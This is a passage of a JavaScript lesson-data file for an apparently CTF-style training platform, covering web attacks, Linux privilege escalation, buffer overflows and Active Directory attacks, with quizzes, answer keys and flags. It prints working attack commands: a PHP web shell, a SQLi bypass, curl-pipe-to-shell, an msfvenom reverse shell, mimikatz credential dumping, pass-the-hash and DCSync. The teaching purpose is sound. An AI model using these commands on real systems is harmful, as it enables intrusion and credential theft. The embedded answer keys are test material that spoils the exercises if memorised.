    <p>Web apps often build file paths from user input — for example, a "view document" feature might do: open the file the user asked for, inside the documents folder. If the app doesn't check what's actually being asked for, you can ask for a file <em>outside</em> that folder entirely.</p>
    <p>The sequence <code>../</code> means "go up one directory level" in both Linux and Windows. Chain a few together and you can walk all the way up to the root of the filesystem, then back down into sensitive files like <code>/etc/passwd</code>.</p>`,
  codeBlocks:[{label:"A vulnerable file-viewer endpoint",code:`# Intended use:
http://target/view?file=report.pdf
# → opens /var/www/documents/report.pdf

# Directory traversal attack:
http://target/view?file=../../../../etc/passwd
# → app builds: /var/www/documents/../../../../etc/passwd
# → which resolves all the way up and back down to /etc/passwd!`}],
  boxes:[{type:"tip",icon:"🧭",text:"Each <code>../</code> moves up exactly one folder. You usually need to chain 3-6 of them to escape a typical web app's folder structure and reach system files."}],
  questionText:"What sequence is used in directory traversal attacks?",
  choices:["./","../","//","~/"],
  answer:"../",
  hint:"The same thing you'd type in a terminal to go up one folder — 'parent directory'."
},
"web-fundamentals::11":{
  title:"Capture the Web Flag (Full Chain)",
  reading:`<h2>Put It All Together — SQLi to Full Compromise</h2>
    <p>Time to chain everything from this room into a real attack. The deployed machine runs <strong>HackBank</strong>, a banking app with the exact SQL injection vulnerability from earlier. Bypass the login as admin, grab the first flag from the dashboard, then use the admin-only file upload feature to get a foothold deep enough to read the second flag.</p>
    <p>HackBank's upload form has no file type validation — exactly the kind of "Unrestricted File Upload" vulnerability that turns a simple login bypass into full command execution.</p>`,
  codeBlocks:[{label:"Step-by-step",code:`# 1. Start the Machine above, open the WebApp link

# 2. On the login form, enter:
Username: ' OR '1'='1
Password: (anything — it's never checked)
# → You're logged in as admin. The first flag is shown
#   right there on the dashboard.

# 3. Create a tiny PHP web shell on your own machine:
echo '<?php system($_GET["cmd"]); ?>' > shell.php

# 4. Use the admin upload form to upload shell.php

# 5. Visit the uploaded shell with a command to read the
#    second flag:
http://TARGET:WEBPORT/uploads/shell.php?cmd=cat+/flags/web_root.txt`}],
  boxes:[{type:"success",icon:"🚩",text:"This mirrors a real-world attack chain: <strong>SQLi login bypass → admin access → unrestricted file upload → remote code execution.</strong> Each individual bug was 'minor' on its own — chained together, they're a full compromise."}],
  questionText:"What is the root flag?",
  choices:null,
  answer:"flag{w3b_sh3ll_r00t3d}",
  hint:"Login as admin with ' OR '1'='1, upload a PHP web shell, visit /uploads/yourshell.php?cmd=cat+/flags/web_root.txt"
},


/* ════════════════════════════════════════════════════
   ROOM 4: LINUX PRIVILEGE ESCALATION (11 tasks)
════════════════════════════════════════════════════ */
"privilege-escalation::0":{
  title:"What is Privilege Escalation?",
  reading:`<h2>From Foothold to Full Control</h2>
    <p>Gaining initial access to a machine almost never gives you full control right away. You typically land as a low-privilege user — able to read your own files, run basic commands, but blocked from anything sensitive. <strong>Privilege escalation</strong> is the process of going from that limited foothold to <code>root</code> — the Linux superuser who can do absolutely anything.</p>
    <p>Root always has User ID <strong>0</strong>. Every other account gets a UID starting from 1000 (or sometimes lower for system services). Checking your UID is always step one.</p>`,
  caseStudy:[
    {emoji:"🔓",who:"The Goal",role:"Becoming Root",desc:"Once you have root, you can read every file, install anything, create backdoor accounts, and the machine is fully yours."}
  ],
  questionText:"What UID does the root user have?",
  choices:["1","0","100","1000"],
  answer:"0",
  hint:"Root always has User ID = 0. Check with: id"
},
"privilege-escalation::1":{
  title:"Check Sudo Rights",
  reading:`<h2>The First Command Every Hacker Runs</h2>
    <p><code>sudo -l</code> ("list") shows exactly which commands your current user is allowed to run as root via sudo — and crucially, whether a password is required. If a misconfigured server allows you to run something like <code>vim</code>, <code>python</code>, or <code>find</code> as root with <strong>NOPASSWD</strong>, you can often turn that single permission into a full root shell within seconds.</p>
    <p>This is consistently the #1 first check in any privilege escalation engagement, because when it works, it's the fastest path to root by far.</p>`,
  codeBlocks:[{label:"Checking sudo rights",code:`sudo -l
# Matching Defaults entries for player on hacklab:
# User player may run the following commands on hacklab:
#     (ALL) NOPASSWD: /usr/bin/vim`}],
  boxes:[{type:"danger",icon:"⚠️",text:"NOPASSWD next to almost any program that can spawn a shell — vim, less, find, python, perl — is a near-guaranteed root shell. Always check GTFOBins for the specific binary."}],
  questionText:"What command lists your sudo privileges?",
  choices:["sudo -v","sudo -l","whoami sudo","sudo list"],
  answer:"sudo -l",
  hint:"Lowercase L. Lists what you're allowed to run as sudo."
},
"privilege-escalation::2":{
  title:"SUID Binaries",
  reading:`<h2>Programs That Run as Someone Else</h2>
    <p>The <strong>SUID</strong> (Set User ID) permission bit makes a program run with the privileges of whoever <em>owns</em> the file — not whoever <em>runs</em> it. If root owns a SUID binary, and that binary can be tricked into running arbitrary commands, anyone who executes it temporarily becomes root.</p>
    <p><code>find / -perm -4000</code> searches the entire filesystem for files with this bit set. <code>4000</code> is the octal value of the SUID permission flag.</p>`,
  codeBlocks:[{label:"Finding SUID binaries",code:`find / -perm -4000 -type f 2>/dev/null
# /usr/bin/vim.basic
# /usr/bin/sudo
# /usr/bin/passwd`}],
  questionText:"What find command locates SUID binaries?",
  choices:["find / -type x","find / -perm -4000","find / -suid","find / -owner root"],
  answer:"find / -perm -4000",
  hint:"4000 is the SUID bit. Files with this bit run as their owner."
},
"privilege-escalation::3":{
  title:"GTFOBins — Exploit Common Binaries",
  reading:`<h2>The Privesc Cheat Sheet</h2>
    <p><strong>GTFOBins</strong> (gtfobins.github.io) is a curated catalogue of standard Unix binaries and exactly how each one can be abused to escalate privileges, bypass restrictions, or break out of restricted shells — if you have sudo rights or the SUID bit on them.</p>
    <p>Found a binary you can run as root via <code>sudo -l</code> or the SUID search? Look it up on GTFOBins by name. It almost certainly has a documented exploitation technique, copy-paste ready.</p>`,
  boxes:[{type:"tip",icon:"📖",text:"Search GTFOBins for: vim, find, python, less, more, awk, nano, man, perl — these are the most commonly exploitable binaries in CTFs and real misconfigured systems."}],
  questionText:"What website lists ways to exploit Linux binaries for privilege escalation?",
  choices:["exploit-db.com","gtfobins","cvedetails.com","hackerone.com"],
  answer:"gtfobins",
  hint:"GTFOBins = Get The F*** Out Binaries. Check it for any sudo binary."
},
"privilege-escalation::4":{
  title:"Cron Jobs",
  reading:`<h2>Scheduled Tasks Running as Root</h2>
    <p><strong>Cron</strong> runs scheduled commands automatically — backups, log rotation, cleanup scripts. Many of these jobs run <em>as root</em>, even if a low-privilege user can write to the script being run. If you can edit a script that root's cron job executes, your code runs as root the next time the schedule fires.</p>
    <p><code>/etc/crontab</code> is the system-wide schedule file. Always check it, along with <code>/etc/cron.d/</code> and the permissions on any scripts it calls.</p>`,
  codeBlocks:[{label:"Checking scheduled tasks",code:`cat /etc/crontab
# */5 * * * * root /opt/backup.sh
# ↑ runs every 5 minutes, AS ROOT

ls -la /opt/backup.sh
# if this file is writable by you, edit it to add your
# own command — it'll run as root within 5 minutes.`}],
  questionText:"What file contains system-wide scheduled cron jobs?",
  choices:["/etc/cron","/etc/crontab","/var/cron","/etc/schedule"],
  answer:"/etc/crontab",
  hint:"The main crontab file. Also check /etc/cron.d/ and /var/spool/cron/"
},
"privilege-escalation::5":{
  title:"Writable /etc/passwd",
  reading:`<h2>The Most Direct Privesc There Is</h2>
    <p><code>/etc/passwd</code> lists every user account on the system. Each line follows the format <code>username:password_field:UID:GID:comment:home:shell</code>. If this file is ever writable by your low-privilege user — a serious misconfiguration — you can simply add a brand new line creating a fresh user with UID 0.</p>
    <p>You'd generate a password hash with <code>openssl passwd</code>, then append a line like <code>hacker:HASH:0:0:root:/root:/bin/bash</code> — instantly giving yourself a second root account.</p>`,
  codeBlocks:[{label:"Checking writability",code:`ls -la /etc/passwd /etc/shadow
# if /etc/passwd shows -rw-rw-rw- you can edit it directly

# generating a password hash for a new root user:
openssl passwd -1 mynewpassword`}],
  questionText:"What file stores user account information in Linux?",
  choices:["/etc/users","/etc/passwd","/etc/accounts","/etc/login"],
  answer:"/etc/passwd",
  hint:"Every Linux user is listed here. If writable, you can add yourself as root!"
},
"privilege-escalation::6":{
  title:"Kernel Exploits",
  reading:`<h2>When the Kernel Itself Is the Weakness</h2>
    <p>Every Linux kernel version has, at some point, contained vulnerabilities. <code>uname -r</code> reveals exactly which kernel version a machine is running, and a quick search of that version against exploit-db.com or GitHub often turns up a working privilege escalation exploit.</p>
    <p><strong>DirtyCow</strong> (CVE-2016-5195) is the most famous example — a race condition in how the kernel handled copy-on-write memory, affecting nearly every Linux kernel released before late 2016.</p>`,
  codeBlocks:[{label:"Checking kernel version",code:`uname -r
# 5.4.0-generic

cat /etc/os-release
# look up this exact version on exploitdb.com`}],
  boxes:[{type:"danger",icon:"⚠️",text:"Kernel exploits are powerful but risky — a bad one can crash the entire machine. In real engagements, prefer safer techniques (sudo misconfig, SUID, cron) when available before reaching for a kernel exploit."}],
  questionText:"What command shows the Linux kernel version?",
  choices:["uname -r","kernel -v","cat /proc/kernel","ver -k"],
  answer:"uname -r",
  hint:"-r flag shows the kernel release version. Search this version on exploitdb.com"
},
"privilege-escalation::7":{
  title:"PATH Hijacking",
  reading:`<h2>Tricking a Program Into Running Your Code</h2>
    <p>The <strong>PATH</strong> environment variable lists the directories Linux searches, in order, when you type a command. If a privileged script calls a command without specifying its full path (e.g. just <code>ls</code> instead of <code>/bin/ls</code>), and an earlier directory in your PATH contains a file with the same name, your fake version runs instead.</p>
    <p>Attackers exploit this by creating a malicious script named after the expected command, placing it in a writable directory like <code>/tmp</code>, then prepending that directory to PATH before the privileged script runs.</p>`,
  codeBlocks:[{label:"Checking and abusing PATH",code:`echo $PATH
# /usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin

# the attack:
echo '/bin/bash' > /tmp/ls
chmod +x /tmp/ls
export PATH=/tmp:$PATH
# now if a SUID script calls plain "ls", it runs YOUR script`}],
  questionText:"What environment variable defines where Linux looks for commands?",
  choices:["BIN","SHELL","PATH","ROOT"],
  answer:"path",
  hint:"echo $PATH shows the directories searched for commands."
},
"privilege-escalation::8":{
  title:"LinPEAS — Automated PrivEsc",
  reading:`<h2>Let a Script Check Everything For You</h2>
    <p>Manually checking sudo rights, SUID binaries, cron jobs, kernel version, writable files, and dozens of other privesc vectors one-by-one is thorough but slow. <strong>LinPEAS</strong> (Linux Privilege Escalation Awesome Script) automates all of it, scanning a machine and color-coding anything suspicious — red/yellow highlights mean "look here first."</p>
    <p>It's part of the broader PEASS-ng toolkit and is one of the very first things most penetration testers run after landing a foothold on a Linux machine.</p>`,
  codeBlocks:[{label:"Running LinPEAS",code:`curl -L https://github.com/carlospolop/PEASS-ng/releases/latest/download/linpeas.sh | sh

# or download first, then run locally:
wget https://.../linpeas.sh
chmod +x linpeas.sh
./linpeas.sh`}],
  boxes:[{type:"tip",icon:"🤖",text:"LinPEAS output can be long — focus on anything highlighted in red or yellow first. It's automating the exact checks you've just learned manually in this room."}],
  questionText:"What popular script automates Linux privilege escalation checks?",
  choices:["LinEnum","LinPEAS","WinPEAS","PrivChecker"],
  answer:"linpeas",
  hint:"Linux Privilege Escalation Awesome Script. Run it and read the output carefully."
},
"privilege-escalation::9":{
  title:"Get the User Flag",
  reading:`<h2>Apply What You've Learned — Get In</h2>
    <p>Time to actually do it. SSH into the deployed target as the low-privilege <code>player</code> user, and read the first flag from their home directory.</p>`,
  codeBlocks:[{label:"Connecting and finding the flag",code:`ssh player@TARGET_IP -p 22
# password: password123

whoami
cat ~/flag.txt`}],
  questionText:"What is the user flag?",
  choices:null,
  answer:"flag{user_flag_found_123}",
  hint:"SSH login with password123, then: cat ~/flag.txt"
},
"privilege-escalation::10":{
  title:"Escalate to Root",
  reading:`<h2>Chain It Together: From Player to Root</h2>
    <p>You're in as <code>player</code>. Now apply the very first technique from this room — check sudo rights. The target is deliberately misconfigured to allow <code>vim</code> as root with no password, the exact GTFOBins technique from earlier.</p>`,
  codeBlocks:[{label:"Full escalation chain",code:`sudo -l
# (ALL) NOPASSWD: /usr/bin/vim

sudo vim -c ':!/bin/bash'
# you now have a root shell

whoami    # → root
cat /root/root.txt`}],
  boxes:[{type:"success",icon:"🏆",text:"You've just performed a real privilege escalation chain: enumerate sudo rights → identify a GTFOBins-documented technique → execute it → confirm root → capture the flag. This exact pattern applies to countless real-world misconfigured Linux servers."}],
  questionText:"What is the root flag?",
  choices:null,
  answer:"flag{root_flag_you_win_456}",
  hint:"After getting root shell: cat /root/root.txt"
},

/* ════════════════════════════════════════════════════
   ROOM 5: BUFFER OVERFLOW 101 (12 tasks)
════════════════════════════════════════════════════ */
"buffer-overflow::0":{
  title:"What is a Buffer Overflow?",
  reading:`<h2>When Data Spills Past Its Container</h2>
    <p>A <strong>buffer</strong> is a fixed-size block of memory reserved to hold data — say, 64 bytes for a username. If a program writes more data into that buffer than it was sized for, and doesn't check the length first, the extra bytes don't vanish — they spill into whatever memory sits right next to the buffer.</p>
    <p>This is one of the oldest and most powerful exploitation classes in computer security. If the memory that gets overwritten happens to control program execution (like a return address), an attacker can hijack exactly what the program does next.</p>`,
  caseStudy:[
    {emoji:"💥",who:"Why It Still Matters",role:"Decades of Real Exploits",desc:"Buffer overflows have powered some of the most famous exploits in history, from the 1988 Morris Worm to modern game and embedded-device exploits. Languages like C give you no automatic bounds checking — it's entirely up to the programmer."}
  ],
  questionText:"What happens when you write more data than a buffer can hold?",
  choices:["Underflow","Overflow","Truncation","Compression"],
  answer:"overflow",
  hint:"The excess data spills into adjacent memory regions — causing corruption."
},
"buffer-overflow::1":{
  title:"The Stack",
  reading:`<h2>Where Local Variables and Return Addresses Live</h2>
    <p>The <strong>stack</strong> is a region of memory used for function calls. Every time a function is called, a new "stack frame" is pushed containing its local variables and — critically — the <strong>return address</strong>: where execution should resume once the function finishes.</p>
    <p>The stack grows <em>downward</em> — from high memory addresses toward low ones. This matters because a buffer overflow that writes "too far" writes toward higher addresses, eventually reaching that all-important return address sitting above the buffer.</p>`,
  codeBlocks:[{label:"Mental model of a stack frame",code:`Higher addresses
┌─────────────────────┐
│  Return Address      │ ← overflow target!
├─────────────────────┤
│  Saved EBP            │
├─────────────────────┤
│  Local buffer[64]     │ ← if you overflow this...
└─────────────────────┘
Lower addresses          ...you overwrite what's above it`}],
  questionText:"Which direction does the stack grow in memory?",
  choices:["Upward","Downward","Sideways","Randomly"],
  answer:"downward",
  hint:"High addresses to low addresses. Stack grows DOWN."
},
"buffer-overflow::2":{
  title:"CPU Registers",
  reading:`<h2>The Few Variables That Run the Whole Show</h2>
    <p>x86 CPUs use a small set of registers to track program execution. The three you'll see constantly in exploit development:</p>
    <ul>
      <li><strong>EIP</strong> — Extended Instruction Pointer. Points to the <em>next instruction to execute</em>. Controlling EIP means controlling what the CPU does next.</li>
      <li><strong>ESP</strong> — Extended Stack Pointer. Points to the top of the current stack.</li>
      <li><strong>EBP</strong> — Extended Base Pointer. Points to the base of the current function's stack frame.</li>
    </ul>
    <p>The entire goal of a classic stack-based buffer overflow exploit is to overwrite EIP with an address you choose — redirecting execution to your own shellcode.</p>`,
  questionText:"What register controls the next instruction to be executed?",
  choices:["ESP","EBP","EIP","EAX"],
  answer:"eip",
  hint:"Extended Instruction Pointer — the most important register for exploitation."
},
"buffer-overflow::3":{
  title:"Fuzzing — Finding the Crash",
  reading:`<h2>Breaking Things on Purpose, Methodically</h2>
    <p><strong>Fuzzing</strong> means feeding a program progressively larger or more unusual inputs to find where it breaks. For a buffer overflow hunt, that usually means sending strings of increasing length — 100 'A' characters, then 500, then 1000 — until the program crashes.</p>
    <p>A crash is a good sign! It tells you the buffer has a limited size and that limit has been exceeded.</p>`,
  codeBlocks:[{label:"A simple fuzzing input",code:`python3 -c "print('A'*1000)" | ./vulnerable_program
# if the program crashes (segfault), you've found an overflow`}],
  questionText:"What technique sends large random inputs to find crashes?",
  choices:["Linting","Fuzzing","Profiling","Tracing"],
  answer:"fuzzing",
  hint:"Feeding unexpected/random input to find where a program breaks."
},
"buffer-overflow::4":{
  title:"Finding the Offset",
  reading:`<h2>Exactly How Many Bytes Until You Hit EIP</h2>
    <p>Knowing the program crashes with 1000 bytes isn't precise enough — you need to know exactly how many bytes reach EIP. Sending a <strong>cyclic pattern</strong> (a unique, non-repeating sequence) lets you read EIP's value at crash time and look up exactly where in the pattern that value occurred.</p>
    <p>pwntools' <code>cyclic()</code> function generates this kind of De Bruijn sequence automatically.</p>`,
  codeBlocks:[{label:"Generating and using a cyclic pattern",code:`from pwn import *
pattern = cyclic(1000)
# send 'pattern' to the program, let it crash
# then check what's in EIP, and find that value's
# offset in the pattern using cyclic_find()`}],
  questionText:"What pwntools function generates a cyclic pattern to find the offset?",
  choices:["pattern","cyclic","sequence","fuzz"],
  answer:"cyclic",
  hint:"from pwn import *; cyclic(1000) generates a De Bruijn sequence."
},
"buffer-overflow::5":{
  title:"Controlling EIP",
  reading:`<h2>Proving You Own the Crash</h2>
    <p>Once you have the exact offset, the next step is verification: send exactly that many bytes of padding, followed by 4 bytes you control — typically four 'B' characters, which is <code>0x42424242</code> in hexadecimal. If EIP shows exactly that value when the program crashes, you've proven full control over where execution jumps next.</p>`,
  codeBlocks:[{label:"Confirming EIP control",code:`payload = b'A' * offset + b'BBBB'
# send 'payload', then check EIP in your debugger
# if EIP == 0x42424242, you have full control`}],
  questionText:"What hex value represents four letter B's in memory?",
  choices:["41414141","42424242","43434343","44444444"],
  answer:"42424242",
  hint:"ASCII 'B' = 0x42. Four B's = 42424242 in hex."
},
"buffer-overflow::6":{
  title:"Bad Characters",
  reading:`<h2>Bytes That Will Wreck Your Payload</h2>
    <p>Not every byte value can pass cleanly through every input method. The <strong>null byte</strong> (<code>\\x00</code>) terminates C-style strings — if your shellcode contains one, anything after it gets silently cut off. <code>\\x0a</code> (newline) and <code>\\x0d</code> (carriage return) can also break line-based input.</p>
    <p>Before finalizing an exploit, testers send all 256 possible byte values and check which ones survive the round trip intact — anything that gets mangled or stripped is a "bad character" to avoid in the final shellcode.</p>`,
  questionText:"What is the most common bad character that terminates strings?",
  choices:["\\xff","\\x00","\\x0a","\\x20"],
  answer:"\\x00",
  hint:"The null byte. It terminates C strings and breaks most payloads."
},
"buffer-overflow::7":{
  title:"Shellcode",
  reading:`<h2>The Payload That Actually Does Something</h2>
    <p><strong>Shellcode</strong> is small, self-contained machine code — not a script, but raw CPU instructions — designed to do something useful once execution reaches it, classically spawning a shell (hence the name).</p>
    <p>Rather than hand-writing shellcode in assembly, exploit developers typically generate it with <strong>msfvenom</strong>, part of the Metasploit Framework, specifying the target architecture, the action it should take, and the output format needed.</p>`,
  codeBlocks:[{label:"Generating shellcode",code:`msfvenom -p linux/x86/shell_reverse_tcp LHOST=10.10.10.5 LPORT=4444 -f python`}],
  questionText:"What Metasploit tool generates shellcode payloads?",
  choices:["msfconsole","msfvenom","msfencode","msfscan"],
  answer:"msfvenom",
  hint:"msfvenom combines msfpayload and msfencode. Part of Metasploit Framework."
},
"buffer-overflow::8":{
  title:"NOP Sled",
  reading:`<h2>Giving Your Exploit Room to Land</h2>
    <p>Predicting the exact memory address of your shellcode isn't always perfectly precise. A <strong>NOP sled</strong> — a run of <code>\\x90</code> (No Operation) bytes placed before the actual shellcode — solves this: the CPU just slides through each NOP doing nothing, until it eventually "slides" into the real shellcode. It gives small addressing errors room to still succeed.</p>`,
  codeBlocks:[{label:"Typical payload structure",code:`payload = b'\\x90' * 16 + shellcode
# [ NOP sled ] [ actual shellcode ]
# landing anywhere in the NOP sled still reaches the shellcode`}],
  questionText:"What is the hex value of a NOP (No Operation) instruction?",
  choices:["\\x00","\\x90","\\xff","\\x41"],
  answer:"\\x90",
  hint:"0x90 = NOP. A sled of these gives shellcode a larger target to land on."
},
"buffer-overflow::9":{
  title:"Protections — ASLR & NX",
  reading:`<h2>Modern Defenses Against This Exact Attack</h2>
    <p>Decades of buffer overflow exploits led to defensive countermeasures baked into modern operating systems:</p>
    <ul>
      <li><strong>ASLR</strong> (Address Space Layout Randomization) — randomizes memory addresses every time a program runs, making "guess the address" attacks far harder.</li>
      <li><strong>NX/DEP</strong> (No-eXecute / Data Execution Prevention) — marks the stack as non-executable, so even if you control EIP, jumping into injected shellcode on the stack fails outright.</li>
      <li><strong>Stack Canaries</strong> — a secret value placed before the return address that gets checked before returning; if it's been overwritten, the program aborts.</li>
    </ul>`,
  codeBlocks:[{label:"Checking ASLR status",code:`cat /proc/sys/kernel/randomize_va_space
# 0 = disabled, 1 = partial, 2 = full randomization`}],
  questionText:"What protection randomises memory addresses each time a program runs?",
  choices:["NX","Stack Canary","ASLR","PIE"],
  answer:"aslr",
  hint:"Address Space Layout Randomisation. 0=off, 1=partial, 2=full."
},
"buffer-overflow::10":{
  title:"GDB — The GNU Debugger",
  reading:`<h2>Watching the Crash Happen, Step by Step</h2>
    <p><strong>GDB</strong> is the standard Linux debugger for exploit development. It lets you run a program under controlled conditions, set breakpoints, and inspect exactly what's in every register and memory location at any point in execution.</p>
    <p>Extensions like <strong>pwndbg</strong> and <strong>GEF</strong> add exploit-focused features on top of vanilla GDB — colorized register views, automatic stack analysis, and one-command exploit helpers.</p>`,
  codeBlocks:[{label:"Common GDB commands",code:`gdb ./vulnerable_program
run                    # start the program
break *0x08048500      # set a breakpoint at an address
info registers         # show all register values
x/20x $esp             # examine 20 hex words at the stack pointer`}],
  questionText:"What debugger is most commonly used for Linux binary exploitation?",
  choices:["WinDbg","GDB","LLDB","OllyDbg"],
  answer:"gdb",
  hint:"GNU Debugger. Often used with pwndbg or peda plugins for extra features."
},
"buffer-overflow::11":{
  title:"pwntools — Python Exploit Library",
  reading:`<h2>The Standard Toolkit for Writing Exploits</h2>
    <p><strong>pwntools</strong> is a Python library purpose-built for exploit development, used constantly in CTFs and real research. <code>from pwn import *</code> gives you everything in one line: <code>cyclic()</code> for offset-finding, <code>p32()</code>/<code>u32()</code> to pack and unpack integers into raw bytes, <code>process()</code> to run a local binary, and <code>remote()</code> to connect to a target over the network.</p>`,
  codeBlocks:[{label:"A minimal pwntools exploit skeleton",code:`from pwn import *

offset = 76
target_addr = 0xdeadbeef

payload  = b'A' * offset
payload += p32(target_addr)

p = process('./vulnerable_program')
p.sendline(payload)
p.interactive()`}],
  questionText:"What Python library is the standard for writing binary exploits?",
  choices:["scapy","pwntools","requests","ctypes"],
  answer:"pwntools",
  hint:"pip install pwntools. Import with: from pwn import *"
},

/* ════════════════════════════════════════════════════
   ROOM 6: ACTIVE DIRECTORY ATTACKS (10 tasks)
════════════════════════════════════════════════════ */
"active-directory::0":{
  title:"What is Active Directory?",
  reading:`<h2>The Backbone of Corporate Windows Networks</h2>
    <p><strong>Active Directory (AD)</strong> is Microsoft's directory service for managing users, computers, groups, and security policies across an entire Windows network from one central place. An estimated 90% of Fortune 500 companies run AD as the backbone of their internal network.</p>
    <p>The server that runs AD is called a <strong>Domain Controller (DC)</strong>. Every login, password change, and permission check in the network ultimately routes through one.</p>`,
  caseStudy:[
    {emoji:"🏢",who:"Why Attackers Target AD",role:"One Compromise, Whole Network",desc:"Compromising AD doesn't just give access to one machine — it potentially gives control over every computer, user, and resource in the entire organization. This is why AD attacks are central to almost every major corporate breach."}
  ],
  questionText:"What Windows service manages users and computers in enterprise networks?",
  choices:["Group Policy","Active Directory","Windows Defender","PowerShell"],
  answer:"active directory",
  hint:"Microsoft's directory service. Runs on Domain Controllers."
},
"active-directory::1":{
  title:"Key AD Terminology",
  reading:`<h2>The Vocabulary You Need First</h2>
    <ul>
      <li><strong>Domain</strong> — a logical group of users, computers, and resources sharing a common database.</li>
      <li><strong>Domain Controller (DC)</strong> — the server actually running AD and handling authentication.</li>
      <li><strong>Forest</strong> — a collection of one or more domains that trust each other.</li>
      <li><strong>OU (Organisational Unit)</strong> — a folder-like container used to organize users/computers and apply policies.</li>
      <li><strong>GPO (Group Policy Object)</strong> — a set of rules pushed out to computers/users in the domain.</li>
    </ul>`,
  questionText:"What is the server called that runs Active Directory?",
  choices:["File Server","Domain Controller","Print Server","Proxy Server"],
  answer:"domain controller",
  hint:"Abbreviated as DC. All authentication in a Windows domain goes through it."
},
"active-directory::2":{
  title:"AD Enumeration with BloodHound",
  reading:`<h2>Visualizing the Path to Domain Admin</h2>
    <p>An AD environment can have thousands of users, groups, and permission relationships — far too many to track by hand. <strong>BloodHound</strong> solves this by collecting all that data (via its companion tool <strong>SharpHound</strong>) and rendering it as a graph, using graph theory to instantly highlight the <em>shortest path</em> from any compromised user to Domain Admin.</p>
    <p>What might take days of manual enumeration, BloodHound surfaces visually in minutes.</p>`,
  questionText:"What tool maps Active Directory attack paths visually?",
  choices:["Nessus","BloodHound","Nikto","Hydra"],
  answer:"bloodhound",
  hint:"Uses graph theory to find the shortest path to Domain Admin."
},
"active-directory::3":{
  title:"Kerberos Authentication",
  reading:`<h2>The Protocol Behind Every AD Login</h2>
    <p><strong>Kerberos</strong> (named after the three-headed dog of Greek myth) is the authentication protocol AD uses. The flow: you authenticate once and receive a <strong>TGT</strong> (Ticket Granting Ticket); whenever you need to access a specific service, you present that TGT to get a <strong>TGS</strong> (Ticket Granting Service ticket) for just that service.</p>
    <p>This design means your actual password is rarely transmitted repeatedly — but it also creates the exact attack surface that Kerberoasting (next task) exploits.</p>`,
  questionText:"What authentication protocol does Active Directory use?",
  choices:["NTLM only","Kerberos","OAuth","RADIUS"],
  answer:"kerberos",
  hint:"Named after the three-headed dog. Used for all AD authentication."
},
"active-directory::4":{
  title:"Kerberoasting",
  reading:`<h2>Cracking Service Account Passwords Offline</h2>
    <p>Service accounts (used by applications, not humans) register an <strong>SPN</strong> (Service Principal Name). Critically, <em>any</em> authenticated domain user can request a TGS ticket for any service — and that ticket is encrypted using a hash derived from the service account's own password.</p>
    <p>An attacker requests these tickets, takes them offline, and attempts to crack the password hash with tools like Hashcat — no domain admin rights needed just to request the tickets.</p>`,
  codeBlocks:[{label:"Requesting service tickets to crack offline",code:`GetUserSPNs.py domain/user:pass -request
# extracts crackable TGS tickets for every service account`}],
  questionText:"What attack requests Kerberos service tickets to crack offline?",
  choices:["Pass the Hash","Kerberoasting","Golden Ticket","DCSync"],
  answer:"kerberoasting",
  hint:"Request TGS tickets for service accounts, then crack the hash with hashcat."
},
"active-directory::5":{
  title:"Pass the Hash (PtH)",
  reading:`<h2>Authenticating Without Ever Knowing the Password</h2>
    <p>Windows authentication can accept an <strong>NTLM password hash</strong> directly, without ever needing the plaintext password. If an attacker dumps a hash from one compromised machine, they can <strong>pass that hash</strong> to authenticate to other machines as that user — entirely skipping the need to crack it first.</p>`,
  codeBlocks:[{label:"Using a stolen hash to authenticate",code:`evil-winrm -i 10.10.10.5 -u Administrator -H aad3b435b51404eeaad3b435b51404ee:5f4dcc3b5aa765d61d8327deb882cf99`}],
  questionText:"What attack uses password hashes to authenticate without knowing the plaintext?",
  choices:["Kerberoasting","Pass the Hash","Golden Ticket","ASREPRoasting"],
  answer:"pass the hash",
  hint:"You pass the NTLM hash directly to authenticate — no cracking needed."
},
"active-directory::6":{
  title:"Mimikatz — Credential Dumping",
  reading:`<h2>Extracting Secrets Straight from Memory</h2>
    <p><strong>Mimikatz</strong> is the most famous Windows post-exploitation tool, capable of extracting plaintext passwords, hashes, and Kerberos tickets directly from a running system's memory (specifically, the LSASS process). Requires administrator or SYSTEM privileges, but once you have them, it's devastatingly effective.</p>`,
  codeBlocks:[{label:"Dumping all cached credentials",code:`mimikatz # sekurlsa::logonpasswords`}],
  questionText:"What mimikatz command dumps credentials from memory?",
  choices:["lsadump::sam","sekurlsa::logonpasswords","privilege::debug","kerberos::list"],
  answer:"sekurlsa::logonpasswords",
  hint:"Run mimikatz as admin, then use this command to dump all cached credentials."
},
"active-directory::7":{
  title:"DCSync Attack",
  reading:`<h2>Impersonating the Domain Controller Itself</h2>
    <p>Domain Controllers normally replicate password data between each other. <strong>DCSync</strong> abuses this: any account holding specific replication rights can request that data <em>as if it were a Domain Controller</em> — pulling password hashes for any user in the entire domain, including Domain Admin, without ever touching the DC's filesystem directly.</p>`,
  codeBlocks:[{label:"Running DCSync",code:`secretsdump.py domain/user:pass@DC_IP
# or in mimikatz:
lsadump::dcsync /user:krbtgt`}],
  questionText:"What mimikatz module performs a DCSync attack?",
  choices:["lsadump::dcsync","sekurlsa::tickets","kerberos::golden","privilege::debug"],
  answer:"lsadump::dcsync",
  hint:"Simulates domain controller replication to pull any user's hash."
},
"active-directory::8":{
  title:"Golden Ticket Attack",
  reading:`<h2>The Master Key to the Entire Domain</h2>
    <p>Every Kerberos TGT in the domain is ultimately validated using the password hash of one special account: <strong>krbtgt</strong>. If an attacker obtains that single hash (often via DCSync), they can forge a completely valid TGT for <em>any user</em>, including made-up ones, with whatever group memberships they choose.</p>
    <p>This forged ticket — a <strong>Golden Ticket</strong> — is valid by default for 10 years and survives normal password resets, making it one of the most dangerous persistence techniques in AD attacks.</p>`,
  questionText:"What account's hash is needed to create a Golden Ticket?",
  choices:["Administrator","krbtgt","SYSTEM","Guest"],
  answer:"krbtgt",
  hint:"The Kerberos Ticket Granting account. Its hash lets you forge any ticket."
},
"active-directory::9":{
  title:"Lateral Movement",
  reading:`<h2>Spreading Through the Network</h2>
    <p>After compromising one machine, the next step is usually <strong>lateral movement</strong> — using the credentials or hashes you've gathered to access additional machines across the network, gradually working toward higher-value targets like Domain Controllers.</p>
    <p>The <strong>Impacket</strong> toolkit's <code>psexec.py</code> is a Python re-implementation of the classic Sysinternals PsExec tool, letting you execute commands on a remote Windows system using stolen or known credentials.</p>`,
  codeBlocks:[{label:"Moving to another machine",code:`psexec.py domain/admin:password@10.10.10.20 cmd`}],
  questionText:"What Impacket tool executes commands on remote Windows systems?",
  choices:["wmiexec","psexec","smbclient","crackmapexec"],
  answer:"psexec",
  hint:"psexec.py from the Impacket toolkit. Similar to Windows Sysinternals PsExec."
},

